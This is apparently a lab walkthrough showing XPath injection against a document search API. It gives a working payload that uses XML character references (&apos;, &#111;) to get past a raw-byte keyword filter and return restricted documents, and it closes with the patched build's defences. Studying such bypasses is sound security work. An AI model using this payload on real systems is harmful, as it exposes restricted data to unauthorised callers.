# API-02 · Document search API: character references past an input filter

**Goal:** make the documents API return the restricted legal hold notice DOC-2026-0203.
**Engine:** PHP 8.4.27 DOMXPath on libxml2 2.9.14, XPath 1.0.

1. Get an API token (see API-01) and search normally:

   ```xml
   <documentSearch><keywords>retention</keywords><classification>internal</classification></documentSearch>
   ```

2. The query is

   ```text
   /registry/document[@classification='{classification}' and contains(keywords,'{keywords}')]
   ```

   but a body containing a single quote, `or`, `and` or `|` is rejected before it is parsed ("The request contains
   characters or words that are not allowed.").
3. The filter looks at the raw bytes; the query uses the value **after** XML parsing. XML lets you write `'` as
   `&apos;` or `&#39;`, and any character as a character reference, for example `o` as `&#111;`:

   ```xml
   <documentSearch><keywords>x&apos;) &#111;r (@classification=&apos;restricted</keywords><classification>internal</classification></documentSearch>
   ```

   After parsing, the keywords are `x') or (@classification='restricted`, the predicate becomes
   `… and contains(keywords,'x') or (@classification='restricted')`, and the restricted documents, including
   DOC-2026-0203, are in the response. The lab is solved.
4. **This is not XXE.** `&apos;` is one of XML's five predefined entities and `&#111;` is a character reference:
   neither needs a DTD, and any `<!DOCTYPE` is still refused in both builds.
5. The patched build validates the parsed request against a local XML schema, inserts the keywords with
   `DOMXPath::quote()` and removes restricted documents for callers without clearance.
